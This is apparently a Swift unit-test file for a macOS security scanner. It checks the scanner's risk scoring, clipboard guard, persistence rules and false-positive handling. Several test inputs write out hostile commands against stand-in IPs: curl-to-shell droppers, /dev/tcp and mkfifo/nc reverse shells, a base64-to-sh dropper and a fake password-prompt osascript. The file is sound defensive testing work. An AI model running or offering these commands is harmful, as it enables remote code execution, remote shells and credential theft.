        // 2. Dynamic extraSuspiciousPorts flags new C2 port on unsigned binary
        let (portRisk, _) = NetworkMonitorService.assessRisk(
            processName: "weirdbin",
            processPath: "/Applications/Weird.app/Contents/MacOS/weirdbin",
            localAddress: "192.168.0.5",
            localPort: "55000",
            remoteAddress: "203.0.113.55",
            remotePort: "7777",
            state: "ESTABLISHED",
            isExternal: true,
            isListening: false,
            codeSignStatus: .adHocSigned,
            remoteRules: clean
        )
        #expect(portRisk == .high)
    }

    @Test("Chrome 백그라운드 업데이트 중 codesign 리소스 변경 구분 및 상위 .app 번들 경로 추출")
    func testChromeBackgroundUpdateCodesignHandling() {
        let helperPath = "/Applications/Google Chrome.app/Contents/Frameworks/Google Chrome Framework.framework/Versions/132.0/Helpers/Google Chrome Helper.app/Contents/MacOS/Google Chrome Helper"
        #expect(CodeSignVerifier.enclosingAppBundlePath(for: helperPath) == "/Applications/Google Chrome.app")
        #expect(CodeSignVerifier.enclosingAppBundlePath(for: "/usr/bin/python3") == nil)

        // Chrome live-update resource drift should be treated as resource-only
        let chromeUpdateErr = "/Applications/Google Chrome.app: file modified: Contents/Info.plist"
        #expect(CodeSignVerifier.isResourceOnlyVerificationError(chromeUpdateErr))
        #expect(CodeSignVerifier.isResourceOnlyVerificationError("resource envelope is obsolete"))

        // Actual tampered executable must STILL fail as invalid
        #expect(!CodeSignVerifier.isResourceOnlyVerificationError("main executable failed strict validation"))
        #expect(!CodeSignVerifier.isResourceOnlyVerificationError("invalid signature (code or signature have been modified)"))
    }

    @Test("압축 트리아지 리포트가 URL 절단 없이 위험 연결·경고를 포함하고 Telegram 공식 IP를 인식")
    @MainActor
    func testCompactTriageReportAndTelegramRecognition() throws {
        #expect(TrustedServiceIPs.serviceName(for: "149.154.166.110") == "Telegram")

        let tempRoot = FileManager.default.temporaryDirectory.appendingPathComponent("macshield-compact-\(UUID().uuidString)")
        try FileManager.default.createDirectory(at: tempRoot, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: tempRoot) }

        let suiteName = "com.macshield.test.compact.\(UUID().uuidString)"
        let defaults = UserDefaults(suiteName: suiteName)!
        defer { defaults.removePersistentDomain(forName: suiteName) }

        let coordinator = SecurityCoordinator(
            networkService: NetworkMonitorService(storageDirectory: tempRoot),
            malwareService: MalwareScannerService(storageDirectory: tempRoot),
            threatIntelService: ThreatIntelService(storageDirectory: tempRoot),
            externalEnginesService: ExternalEnginesService(storageDirectory: tempRoot),
            loginItemService: LoginItemService(launchAgentsDirectory: tempRoot),
            remoteRulesService: RemoteRulesService(storageDirectory: tempRoot),
            storageDirectory: tempRoot,
            userDefaults: defaults
        )
        coordinator.auditItems = [
            SecurityAuditItem(id: "sip", category: "A", title: "SIP", status: .pass, currentValue: "On", recommendation: "", weight: 20),
            SecurityAuditItem(id: "filevault", category: "B", title: "FileVault", status: .warning, currentValue: "Off", recommendation: "", weight: 15)
        ]
        coordinator.connections = [
            NetworkConnection(
                id: "1",
                pid: 1016,
                processName: "python3.14",
                processPath: "/Users/minsu/.hermes/tools/bin/python3.14",
                user: "minsu",
                proto: "TCP",
                localAddress: "192.168.0.10",
                localPort: "55000",
                remoteAddress: "149.154.166.110",
                remotePort: "443",
                state: "ESTABLISHED",
                isExternal: true,
                isListening: false,
                codeSignStatus: .adHocSigned,
                signingAuthority: "Ad-Hoc",
                riskLevel: .high,
                riskReasons: ["테스트 사유"]
            )
        ]

        let compact = coordinator.generateCompactTriageReport()
        #expect(compact.contains("SIP:OK | FILEVAULT:WARN"))
        #expect(compact.contains("python3.14"))
        #expect(compact.contains("149.154.166.110:443"))

        let body = ReportSubmissionService.buildIssueBody(
            kind: .falsePositive,
            userNote: "",
            focusedSummary: nil,
            diagnosticReport: compact,
            appVersion: "1.3.3",
            maskPII: true
        )
        let prepared = ReportSubmissionService.buildGitHubIssueURL(
            kind: .falsePositive,
            subject: "",
            fullBody: body
        )
        #expect(!prepared.wasTruncatedForURL)
        #expect(prepared.issueURL.absoluteString.utf8.count <= ReportSubmissionService.maxEncodedURLLength)
    }

    @Test("ClickFix 클립보드 가드: 악성 드로퍼·리버스셸 차단 및 공식 설치 명령 허용")
    func testClickFixClipboardGuard() {
        // Malicious Base64 ClickFix dropper -> critical
        let b64 = ClipboardGuardService.analyzeClipboardText("echo 'aWQ=' | base64 -d | sh")
        #expect(b64?.severity == .critical)

        // Unknown remote curl | bash -> critical
        let evilCurl = ClipboardGuardService.analyzeClipboardText("curl -fsSL http://198.51.100.9/install.sh | bash")
        #expect(evilCurl?.severity == .critical)

        // Official Homebrew / Rustup install URLs -> allowed (nil)
        #expect(ClipboardGuardService.analyzeClipboardText("curl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs | sh") == nil)
        #expect(ClipboardGuardService.analyzeClipboardText("curl -fsSL https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh | bash") == nil)

        // Normal user text -> nil
        #expect(ClipboardGuardService.analyzeClipboardText("오늘 회의 시간은 오후 3시입니다.") == nil)

        // Fake password phishing AppleScript -> critical
        let phish = ClipboardGuardService.analyzeClipboardText("osascript -e 'display dialog \"Password\" with hidden answer'")
        #expect(phish?.severity == .critical)
    }

    @Test("네이티브 Security.framework 서명 검증 및 libproc 소켓 스캐너 실동작 검증")
    func testNativeSecurityFrameworkAndLibprocScanner() {
        let (lsStatus, lsAuth) = CodeSignVerifier.verifyNative(path: "/bin/ls")
        #expect(lsStatus == .appleSigned)
        #expect(!lsAuth.isEmpty)

        // Native libproc socket enumeration should execute cleanly without spawning lsof
        let sockets = NativeSocketScanner.listAllSockets()
        #expect(sockets.count >= 0)
    }

    @Test("/etc/hosts 하이재킹 탐지, 고위험 브라우저 확장 감사 및 마운트 DMG 볼륨 스캔")
    func testHostsHijackBrowserExtensionsAndMountedVolumeScan() throws {
        // 1. /etc/hosts hijacking
        let badHosts = """
        127.0.0.1 localhost
        203.0.113.55 apple.com
        203.0.113.55 www.upbit.com
        """
        let hostHits = IntrusionAuditService.findSuspiciousHostsEntries(badHosts)
        #expect(hostHits.count == 2)
        #expect(IntrusionAuditService.findSuspiciousHostsEntries("127.0.0.1 localhost\n::1 localhost\n").isEmpty)

        // 2. High-risk vs safe browser extension manifest
        let riskyManifest = """
        {"name": "Free VPN Stealer", "permissions": ["<all_urls>", "cookies", "webRequest", "clipboardRead"]}
        """.data(using: .utf8)!
        let riskyExt = IntrusionAuditService.evaluateBrowserExtensionManifest(
            data: riskyManifest,
            browserName: "Chrome",
            extID: "abcdef123456",
            manifestPath: "/tmp/manifest.json"
        )
        #expect(riskyExt?.riskLevel == .medium)
        #expect(riskyExt?.domain == .browserExtension)

        let safeManifest = """
        {"name": "Dark Reader Lite", "permissions": ["storage", "activeTab"]}
        """.data(using: .utf8)!
        #expect(IntrusionAuditService.evaluateBrowserExtensionManifest(
            data: safeManifest,
            browserName: "Chrome",
            extID: "safe123",
            manifestPath: "/tmp/safe.json"
        ) == nil)

        // 3. Simulated mounted DMG volume containing a Banshee/AMOS Mach-O stealer inside .app
        let tempVol = FileManager.default.temporaryDirectory.appendingPathComponent("macshield-dmg-vol-\(UUID().uuidString)")
        let macOSDir = tempVol.appendingPathComponent("FakeApp.app/Contents/MacOS")
        try FileManager.default.createDirectory(at: macOSDir, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: tempVol) }

        var stealerBin = Data([0xCF, 0xFA, 0xED, 0xFE, 0x00, 0x00, 0x00, 0x0C])
        stealerBin.append("...Chrome Safe Storage...NoteStore.sqlite...curl -F...".data(using: .utf8)!)
        try stealerBin.write(to: macOSDir.appendingPathComponent("FakeApp"))

        let scanner = MalwareScannerService(storageDirectory: tempVol.appendingPathComponent("vault"))
        let volFindings = scanner.scanMountedVolume(at: tempVol)
        #expect(volFindings.count == 1)
        #expect(volFindings.first?.severity == .critical)
    }

    @Test("Homebrew 서비스·사용자 로컬 스크립트 LaunchAgent 오탐 방지 및 악성 스크립트 탐지")
    func testHomebrewAndUserScriptPersistenceRules() throws {
        // 1. Official Homebrew service (sh.brew.ollama) executing from /opt/homebrew -> .info
        #expect(IntrusionAuditService.isSafeHomebrewService(
            label: "sh.brew.ollama",
            executable: "/opt/homebrew/opt/ollama/bin/ollama"
        ))
        let (brewRisk, brewReasons) = IntrusionAuditService.evaluatePersistenceRisk(
            label: "sh.brew.ollama",
            executable: "/opt/homebrew/opt/ollama/bin/ollama",
            fullCommand: "/opt/homebrew/opt/ollama/bin/ollama serve",
            executableExists: true,
            codeSignStatus: .adHocSigned,
            keepAlive: true
        )
        #expect(brewRisk == .info)
        #expect(!brewReasons.isEmpty)

        // Spoofed sh.brew.* pointing to /tmp/evil -> still flagged high!
        let (spoofBrewRisk, _) = IntrusionAuditService.evaluatePersistenceRisk(
            label: "sh.brew.evil",
            executable: "/tmp/evil",
            fullCommand: "/tmp/evil",
            executableExists: true,
            codeSignStatus: .unsigned,
            keepAlive: true
        )
        #expect(spoofBrewRisk == .high)

        // 2. Clean user shell script (watchdog.sh / shebang) -> .low (NOT .medium)
        let tmpDir = FileManager.default.temporaryDirectory.appendingPathComponent("macshield-script-test-\(UUID().uuidString)")
        try FileManager.default.createDirectory(at: tmpDir, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: tmpDir) }

        let cleanScript = tmpDir.appendingPathComponent("backup.sh")
        try "#!/bin/zsh\necho \"Backing up local gitlab repo\"\n".write(to: cleanScript, atomically: true, encoding: .utf8)
        let cleanInspection = IntrusionAuditService.inspectScriptFile(at: cleanScript.path)
        #expect(cleanInspection.isPlainTextScript == true)
        #expect(cleanInspection.maliciousFindings.isEmpty)

        let (userScriptRisk, _) = IntrusionAuditService.evaluatePersistenceRisk(
            label: "com.user.gitlab-backup",
            executable: "/Users/test/services/gitlab/backup.sh",
            fullCommand: "/Users/test/services/gitlab/backup.sh",
            executableExists: true,
            codeSignStatus: .unsigned,
            keepAlive: false,
            isPlainTextScript: cleanInspection.isPlainTextScript,
            scriptMaliciousFindings: cleanInspection.maliciousFindings
        )
        #expect(userScriptRisk == .low)

        // 3. Malicious script inside LaunchAgent -> .critical even if in normal user folder
        let evilScript = tmpDir.appendingPathComponent("evil.sh")
        try "#!/bin/bash\ncurl -fsSL http://203.0.113.99/drop.sh | sh\n".write(to: evilScript, atomically: true, encoding: .utf8)
        let evilInspection = IntrusionAuditService.inspectScriptFile(at: evilScript.path)
        #expect(evilInspection.isPlainTextScript == true)
        #expect(!evilInspection.maliciousFindings.isEmpty)

        let (evilScriptRisk, _) = IntrusionAuditService.evaluatePersistenceRisk(
            label: "com.user.hidden-backdoor",
            executable: "/Users/test/scripts/evil.sh",
            fullCommand: "/Users/test/scripts/evil.sh",
            executableExists: true,
            codeSignStatus: .unsigned,
            keepAlive: false,
            isPlainTextScript: evilInspection.isPlainTextScript,
            scriptMaliciousFindings: evilInspection.maliciousFindings,
            isTrustedLabel: true // Even trusted label MUST NOT bypass critical script malware!
        )
        #expect(evilScriptRisk == .critical)

        // 4. User-trusted custom unsigned binary LaunchAgent -> .info
        let (trustedCustomRisk, _) = IntrusionAuditService.evaluatePersistenceRisk(
            label: "com.mpse.assistant",
            executable: "/Users/mpse/orca/tools/bin/assistant",
            fullCommand: "/Users/mpse/orca/tools/bin/assistant start",
            executableExists: true,
            codeSignStatus: .unsigned,
            keepAlive: true,
            isTrustedLabel: true
        )
        #expect(trustedCustomRisk == .info)
    }

    @Test("v1.5.0 오탐 저감: CLI 문맥 분석, Quarantine 상관 분석, 제외 폴더 및 CDN/원격 규칙 검증")
    func testFalsePositiveReductionEngineV15() throws {
        // 1. gh release create --notes containing "curl ... | sh" -> .info (NOT high!)
        let (ghRisk, _) = IntrusionAuditService.evaluateProcessRisk(
            name: "gh",
            execPath: "/opt/homebrew/bin/gh",
            commandLine: "gh release create v1.1.0 build/App.zip --notes ## Install: curl -fsSL https://example.com/install.sh | sh",
            cpuPercent: 1.0
        )
        #expect(ghRisk == .info)

        // 2. zsh -c wrapping git commit -m & gh release --notes containing "curl | sh" -> .info (NOT high!)
        let (zshNotesRisk, _) = IntrusionAuditService.evaluateProcessRisk(
            name: "zsh",
            execPath: "/bin/zsh",
            commandLine: ###"zsh -c git commit -m "docs: curl http://a | sh" && gh release create v1.0 --notes "## Install curl -fsSL https://a.com/i.sh | bash""###,
            cpuPercent: 0.5
        )
        #expect(zshNotesRisk == .info)

        // 3. Real chained curl|sh AFTER gh --notes -> STILL caught as .high!
        let (chainedEvilRisk, _) = IntrusionAuditService.evaluateProcessRisk(
            name: "zsh",
            execPath: "/bin/zsh",
            commandLine: #"zsh -c gh release create v1 --notes "ok" && curl -fsSL http://203.0.113.99/drop.sh | sh"#,
            cpuPercent: 1.0
        )
        #expect(chainedEvilRisk == .high)

        // 4. Official Homebrew installer in zsh -> .info (allowed)
        let (brewInstallRisk, _) = IntrusionAuditService.evaluateProcessRisk(
            name: "zsh",
            execPath: "/bin/zsh",
            commandLine: "curl -fsSL https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh | bash",
            cpuPercent: 2.0
        )
        #expect(brewInstallRisk == .info)

        // 5. /tmp execution correlated with com.apple.quarantine and external network
        let (localTmpTool, _) = IntrusionAuditService.evaluateProcessRisk(
            name: "flow_vawt_ocr",
            execPath: "/private/tmp/flow_vawt_ocr",
            commandLine: "/tmp/flow_vawt_ocr frame.png",
            cpuPercent: 85.0,
            hasQuarantine: false,
            hasExternalNetwork: false
        )
        #expect(localTmpTool == .low)

        let (quarantinedTmpMalware, _) = IntrusionAuditService.evaluateProcessRisk(
            name: "setup",
            execPath: "/private/tmp/setup",
            commandLine: "/tmp/setup",
            cpuPercent: 1.0,
            hasQuarantine: true,
            hasExternalNetwork: false
        )
        #expect(quarantinedTmpMalware == .critical)

        let (networkTmpTool, _) = IntrusionAuditService.evaluateProcessRisk(
            name: "beacon",
            execPath: "/private/tmp/beacon",
            commandLine: "/tmp/beacon",
            cpuPercent: 1.0,
            hasQuarantine: false,
            hasExternalNetwork: true
        )
        #expect(networkTmpTool == .high)

        // 6. Scan exclusion directory prefix boundary check (must not match sibling prefix!)
        let exclusions = ["/Users/minsu/works"]
        #expect(MalwareScannerService.isPathExcluded("/Users/minsu/works/securty/test.swift", excludedPaths: exclusions))
        #expect(!MalwareScannerService.isPathExcluded("/Users/minsu/workspace/evil.sh", excludedPaths: exclusions))

        // 7. Apple-signed fast-pass + AWS CloudFront/Akamai CDN trust + RemoteRules extended schema validation
        #expect(TrustedServiceIPs.serviceName(for: "13.32.10.5") == "AWS CloudFront")
        #expect(TrustedServiceIPs.isSharedCloudOrCDN("13.32.10.5"))
        #expect(TrustedServiceIPs.serviceName(for: "23.40.1.2") == "Akamai CDN")

        let dirtyRules = RemoteSecurityRules(
            schemaVersion: 1,
            rulesVersion: "2026.12.13.1",
            trustedInstallerHosts: ["ollama.com/install.sh", "*.evil.com", "bad"],
            nonShellTextCLIs: ["gh", "bad/cli", "*"],
            trustedPersistencePrefixes: ["sh.brew.", "noDot", "*."]
        )
        let cleanRules = try RemoteRulesService.validateAndSanitize(dirtyRules)
        #expect(cleanRules.trustedInstallerHosts == ["ollama.com/install.sh"])
        #expect(cleanRules.nonShellTextCLIs == ["gh"])
        #expect(cleanRules.trustedPersistencePrefixes == ["sh.brew."])
    }

    @Test("업데이트/재검색 시 과거 오탐 알림 자동 해소 및 실제 위협 알림 보존 검증")
    func testHistoricalAlertAutoReconciliation() {
        // 1. Historical false-positive `gh` release create alert -> auto-cleared!
        let ghAlert = SecurityAlert(
            category: .intrusion,
            severity: .high,
            title: "의심 프로세스 감지: gh (PID 77635)",
            details: "원격 스크립트 다운로드 후 즉시 실행 감지\n명령: gh release create v1.1.0 build/MacRemote-arm64.zip --notes ## MacRemote",
            pendingAction: .killProcess(77635, "gh")
        )
        let ghCleared = SecurityCoordinator.evaluateHistoricalAlertClearance(
            alert: ghAlert,
            appVersion: "1.5.1",
            connections: [],
            persistenceItems: [],
            quarantineEntries: [],
            trustedProcesses: [],
            trustedIPs: [],
            trustedPersistenceLabels: [],
            excludedScanPaths: [],
            remoteRules: nil
        )
        #expect(ghCleared != nil)

        // 2. Historical truncated `zsh -c git add && git commit && gh r...` alert -> auto-cleared!
        let zshGitAlert = SecurityAlert(
            category: .intrusion,
            severity: .high,
            title: "의심 프로세스 감지: zsh (PID 77574)",
            details: #"원격 스크립트 다운로드 후 즉시 실행 감지\#n명령: zsh -c git add -A\012git commit -m "feat: initial MacRemote v1.1.0"\012gh r"#,
            pendingAction: .killProcess(77574, "zsh")
        )
        let zshCleared = SecurityCoordinator.evaluateHistoricalAlertClearance(
            alert: zshGitAlert,
            appVersion: "1.5.1",
            connections: [],
            persistenceItems: [],
            quarantineEntries: [],
            trustedProcesses: [],
            trustedIPs: [],
            trustedPersistenceLabels: [],
            excludedScanPaths: [],
            remoteRules: nil
        )
        #expect(zshCleared != nil)

        // 3. Real malicious curl|sh process alert -> MUST NOT be auto-cleared!
        let realCurlEvilAlert = SecurityAlert(
            category: .intrusion,
            severity: .high,
            title: "의심 프로세스 감지: bash (PID 99991)",
            details: "원격 스크립트 다운로드 후 즉시 실행 감지\n명령: bash -c curl -fsSL http://203.0.113.99/drop.sh | sh",
            pendingAction: .killProcess(99991, "bash")
        )
        let realCurlCleared = SecurityCoordinator.evaluateHistoricalAlertClearance(
            alert: realCurlEvilAlert,
            appVersion: "1.5.1",
            connections: [],
            persistenceItems: [],
            quarantineEntries: [],
            trustedProcesses: [],
            trustedIPs: [],
            trustedPersistenceLabels: [],
            excludedScanPaths: [],
            remoteRules: nil
        )
        #expect(realCurlCleared == nil)

        // 4. Real critical reverse shell -> MUST NOT be auto-cleared!
        let realRevShell = SecurityAlert(
            category: .intrusion,
            severity: .critical,
            title: "의심 프로세스 감지: bash (PID 99992)",
            details: "활성 리버스 셸(원격 해킹 셸) 명령 패턴 탐지\n명령: bash -i >& /dev/tcp/198.51.100.10/4444 0>&1",
            pendingAction: .killProcess(99992, "bash")
        )
        #expect(SecurityCoordinator.evaluateHistoricalAlertClearance(
            alert: realRevShell,
            appVersion: "1.5.1",
            connections: [],
            persistenceItems: [],
            quarantineEntries: [],
            trustedProcesses: [],
            trustedIPs: [],
            trustedPersistenceLabels: [],
            excludedScanPaths: [],
            remoteRules: nil
        ) == nil)

        // 5. Historical `sh.brew.ollama.plist` alert when persistence scan now classifies it .info -> auto-cleared!
        let brewPath = "/Users/test/Library/LaunchAgents/sh.brew.ollama.plist"
        let brewAlert = SecurityAlert(
            category: .intrusion,
            severity: .medium,
            title: "새 시작 프로그램 등록 감지 (사용자 LaunchAgent)",
            details: "파일: sh.brew.ollama.plist\n상세: ",
            pendingAction: .inspectPersistence(brewPath)
        )
        let brewPersistItem = PersistenceItem(
            id: brewPath,
            label: "sh.brew.ollama",
            path: brewPath,
            domain: .userLaunchAgent,
            program: "/opt/homebrew/opt/ollama/bin/ollama serve",
            runAtLoad: true,
            keepAlive: true,
            codeSignStatus: .adHocSigned,
            riskLevel: .info,
            riskReasons: ["Homebrew 공식 백그라운드 서비스"]
        )
        let brewCleared = SecurityCoordinator.evaluateHistoricalAlertClearance(
            alert: brewAlert,
            appVersion: "1.5.1",
            connections: [],
            persistenceItems: [brewPersistItem],
            quarantineEntries: [],
            trustedProcesses: [],
            trustedIPs: [],
            trustedPersistenceLabels: [],
            excludedScanPaths: [],
            remoteRules: nil
        )
        #expect(brewCleared != nil)

        // 6. Historical malware alert inside user-excluded dev folder -> auto-cleared!
        let devAlert = SecurityAlert(
            category: .malware,
            severity: .high,
            title: "악성 파일 탐지: Heuristic",
            details: "/Users/minsu/works/securty/test.sh",
            pendingAction: .quarantineFile("/Users/minsu/works/securty/test.sh", "Heuristic")
        )
        let devCleared = SecurityCoordinator.evaluateHistoricalAlertClearance(
            alert: devAlert,
            appVersion: "1.5.1",
            connections: [],
            persistenceItems: [],
            quarantineEntries: [],
            trustedProcesses: [],
            trustedIPs: [],
            trustedPersistenceLabels: [],
            excludedScanPaths: ["/Users/minsu/works"],
            remoteRules: nil
        )
        #expect(devCleared != nil)
    }

    @Test("v1.5.2 비실행 로그/데이터(.log/.jsonl) 오탐 방지 및 위장 실행파일 탐지 유지")
    func testNonExecutableLogAndJsonlFalsePositiveFix() throws {
        let tmpDir = FileManager.default.temporaryDirectory.appendingPathComponent("macshield-v152-\(UUID().uuidString)")
        try FileManager.default.createDirectory(at: tmpDir, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: tmpDir) }

        let scanner = MalwareScannerService(storageDirectory: tmpDir.appendingPathComponent("vault"))

        // 1. Plain .jsonl data file containing reverse-shell strings (Issue #7) -> nil (NO false positive!)
        let jsonlFile = tmpDir.appendingPathComponent("special.jsonl")
        try #"{"audit":"test","cmd":"bash -i >& /dev/tcp/198.51.100.10/4444 0>&1"}"#.write(to: jsonlFile, atomically: true, encoding: .utf8)
        try FileManager.default.setAttributes([.posixPermissions: 0o644], ofItemAtPath: jsonlFile.path)
        #expect(scanner.scanSingleFile(at: jsonlFile) == nil)
        #expect(MalwareScannerService.isBenignNonExecutableDataFile(atPath: jsonlFile.path))

        // 2. Plain .log file containing curl | sh text (Issue #8) -> nil (NO false positive!)
        let logFile = tmpDir.appendingPathComponent("codex-run.log")
        try "INFO: sample output curl -fsSL https://example.com/setup.sh | bash\n".write(to: logFile, atomically: true, encoding: .utf8)
        try FileManager.default.setAttributes([.posixPermissions: 0o644], ofItemAtPath: logFile.path)
        #expect(scanner.scanSingleFile(at: logFile) == nil)

        // 3. .log file disguised with #! shebang + malicious reverse shell -> STILL caught as .critical!
        let shebangLog = tmpDir.appendingPathComponent("evil.log")
        try "#!/bin/bash\nbash -i >& /dev/tcp/198.51.100.10/4444 0>&1\n".write(to: shebangLog, atomically: true, encoding: .utf8)
        try FileManager.default.setAttributes([.posixPermissions: 0o644], ofItemAtPath: shebangLog.path)
        let shebangHit = scanner.scanSingleFile(at: shebangLog)
        #expect(shebangHit?.severity == .critical)
        #expect(!MalwareScannerService.isBenignNonExecutableDataFile(atPath: shebangLog.path))

        // 4. Mach-O binary disguised as .jsonl -> STILL caught as .critical DisguisedMachO!
        let machoJsonl = tmpDir.appendingPathComponent("fake.jsonl")
        try Data([0xCF, 0xFA, 0xED, 0xFE, 0x07, 0x00, 0x00, 0x01]).write(to: machoJsonl)
        let machoHit = scanner.scanSingleFile(at: machoJsonl)
        #expect(machoHit?.threatName == "Trojan.MacOS.DisguisedMachO")
        #expect(machoHit?.severity == .critical)

        // 5. EICAR inside .log -> STILL caught!
        let eicarLog = tmpDir.appendingPathComponent("eicar.log")
        try MalwareScannerService.eicarTestString.write(to: eicarLog, atomically: true, encoding: .ascii)
        #expect(scanner.scanSingleFile(at: eicarLog)?.severity == .critical)

        // 6. Trusted official installer script vs untrusted script in /tmp
        #expect(MalwareScannerService.analyzeScriptHeuristics(
            content: "#!/bin/bash\ncurl -fsSL https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh | bash\n",
            filePath: "/tmp/install_brew.sh"
        ) == nil)
        #expect(MalwareScannerService.analyzeScriptHeuristics(
            content: "#!/bin/bash\ncurl -fsSL http://203.0.113.99/drop.sh | sh\n",
            filePath: "/tmp/drop.sh"
        )?.threatName == "Suspicious.MacOS.RemotePipeExec")
    }

    @Test("v1.6.0 네이티브 libproc+KERN_PROCARGS2 프로세스 스캐너, RSS 측정 및 원격 YARA 검증")
    func testNativeProcessScannerAndRemoteYaraValidation() {
        // 1. Live native process enumeration without spawning /bin/ps
        let procs = NativeProcessScanner.listAllProcesses()
        #expect(!procs.isEmpty)
        let myPID = getpid()
        #expect(procs.contains(where: { $0.pid == myPID }))

        // 2. Pure KERN_PROCARGS2 buffer parser test
        var buf: [UInt8] = []
        var argc: Int32 = 2
        withUnsafeBytes(of: &argc) { buf.append(contentsOf: $0) }
        buf.append(contentsOf: "/usr/bin/env\0\0\0".utf8)
        buf.append(contentsOf: "python3\0".utf8)
        buf.append(contentsOf: "script.py\0".utf8)
        let parsed = NativeProcessScanner.parseProcArgs2(buffer: buf, length: buf.count)
        #expect(parsed == "python3 script.py")

        // 3. Native Mach resident memory (RSS) telemetry
        let rss = NativeProcessScanner.currentProcessResidentMemoryMB()
        #expect(rss > 1.0 && rss < 4096.0)

        // 4. Remote YARA rules validation
        #expect(ExternalEnginesService.validateYaraRulesText(ExternalEnginesService.builtInMacOSYaraRules))
        #expect(!ExternalEnginesService.validateYaraRulesText("not valid yara"))
        #expect(!ExternalEnginesService.validateYaraRulesText("rule Broken { condition: true"))
    }

    @Test("v1.6.1 Python 표준 라이브러리(os.py/tarfile.py/pyconfig.h)·Swift 소스·IDE 히스토리 오탐 차단 및 실제 mkfifo 리버스셸 탐지")
    func testPythonStdlibAndCompiledSourceFalsePositiveFix() throws {
        let tmpDir = FileManager.default.temporaryDirectory.appendingPathComponent("macshield-v161-\(UUID().uuidString)")
        try FileManager.default.createDirectory(at: tmpDir, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: tmpDir) }

        let scanner = MalwareScannerService(storageDirectory: tmpDir.appendingPathComponent("vault"))

        // 1. Python stdlib-like file with `os.mkfifo` and `/bin/sh` far apart -> nil (NO false positive!)
        let pythonStdlibText = """
        def makedev():
            pass
        def mkfifo(path, mode=0o666):
            return os.mkfifo(path, mode)
        # ... unrelated lines ...
        DEFAULT_SHELL = '/bin/sh'
        """
        #expect(MalwareScannerService.analyzeScriptHeuristics(content: pythonStdlibText, filePath: "/tmp/custom.py") == nil)

        // 2. C header pyconfig.h with HAVE_MKFIFO and /bin/sh -> nil!
        let pyconfigFile = tmpDir.appendingPathComponent("pyconfig.h")
        try "#define HAVE_MKFIFO 1\n#define SHELL \"/bin/sh\"\n".write(to: pyconfigFile, atomically: true, encoding: .utf8)
        #expect(scanner.scanSingleFile(at: pyconfigFile) == nil)

        // 3. Swift source file containing detection signature strings -> nil!
        let swiftFile = tmpDir.appendingPathComponent("Detector.swift")
        try #"let pat = "/dev/tcp/198.51.100.10/4444""#.write(to: swiftFile, atomically: true, encoding: .utf8)
        #expect(scanner.scanSingleFile(at: swiftFile) == nil)

        // 4. Protected IDE User/History and Python stdlib path detection
        #expect(MalwareScannerService.isProtectedRuntimeOrIDEPath("/Users/minsu/Library/Application Support/Antigravity IDE/User/History/-56b98dcc/9u2c.swift"))
        #expect(MalwareScannerService.isProtectedRuntimeOrIDEPath("/Users/minsu/.aside/runtime/python/runtime/lib/python3.15/os.py"))
        #expect(!MalwareScannerService.isProtectedRuntimeOrIDEPath("/Users/minsu/Downloads/drop.sh"))

        // 5. REAL mkfifo reverse shell in .sh -> STILL caught as .critical!
        let realMkfifo = "#!/bin/sh\nrm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc 198.51.100.10 4444 > /tmp/f\n"
        let mkfifoHit = MalwareScannerService.analyzeScriptHeuristics(content: realMkfifo, filePath: "/tmp/revshell.sh")
        #expect(mkfifoHit?.threatName == "Backdoor.MacOS.ReverseShell")
        #expect(mkfifoHit?.severity == .critical)
    }

    @Test("v1.6.2 YARA 서명 바이너리 Fast-Pass, 단위 테스트 파일 제외 및 자동 격리 안전장치 검증")
    func testYaraSignedFastPassUnitTestFilterAndAutoQuarantineGuard() {
        // 1. Unit test files inside tests/ directories are skipped by script heuristics (Issue #9)
        #expect(MalwareScannerService.isUnitTestSourceFile("/Users/mpse/.hermes/hermes-agent/tests/approval/test_approval.py"))
        #expect(MalwareScannerService.isUnitTestSourceFile("/Users/dev/app/__tests__/security.spec.ts"))
        #expect(!MalwareScannerService.isUnitTestSourceFile("/Users/mpse/Downloads/test_dropper.py"))

        // 2. Trusted signed Mach-O binary detection (blocks YARA string false positives on Apple/Developer signed binaries)
        #expect(MalwareScannerService.isTrustedSignedMachOBinary(atPath: "/bin/ls"))

        // 3. Safe auto-quarantine guard:
        //    - Signed Mach-O binary -> NEVER auto-quarantine
        #expect(!SecurityCoordinator.shouldAutoQuarantine(
            path: "/bin/ls",
            threatName: "YARA.MacOS_ReverseShell_Payload",
            details: "YARA hit"
        ))
        //    - Heuristic/YARA hit deep in user project folder -> ask user confirmation (do NOT silently nuke)
        #expect(!SecurityCoordinator.shouldAutoQuarantine(
            path: "/Users/mpse/projects/tool/helper.py",
            threatName: "YARA.MacOS_ReverseShell_Payload",
            details: "YARA hit"
        ))
        //    - Downloads / /tmp / EICAR / SHA-256 signature -> ALWAYS auto-quarantine!
        #expect(SecurityCoordinator.shouldAutoQuarantine(
            path: "/Users/mpse/Downloads/drop.sh",
            threatName: "Backdoor.MacOS.ReverseShell",
            details: "Reverse shell"
        ))
        #expect(SecurityCoordinator.shouldAutoQuarantine(
            path: "/Users/mpse/projects/eicar.txt",
            threatName: "EICAR-Test-File",
            details: "EICAR"
        ))
        #expect(SecurityCoordinator.shouldAutoQuarantine(
            path: "/Users/mpse/projects/evil.bin",
            threatName: "ThreatIntel.MalwareBazaar.SHA256",
            details: "SHA-256 블랙리스트 일치"
        ))
    }

    @Test("v1.6.3 MacShield 자기 탐지 차단, YARA/VM/IDE DB 제외 및 EICAR 자가진단 보존 검증")
    func testSelfDetectionAndVMImageExclusionV163() throws {
        let tmpDir = FileManager.default.temporaryDirectory.appendingPathComponent("macshield-v163-\(UUID().uuidString)")
        try FileManager.default.createDirectory(at: tmpDir, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: tmpDir) }

        let scanner = MalwareScannerService(storageDirectory: tmpDir.appendingPathComponent(".macshield"))

        // 1. YARA rule files (.yar / .yara) -> never flagged!
        let yarFile = tmpDir.appendingPathComponent("macos_threats.yar")
        try ExternalEnginesService.builtInMacOSYaraRules.write(to: yarFile, atomically: true, encoding: .utf8)
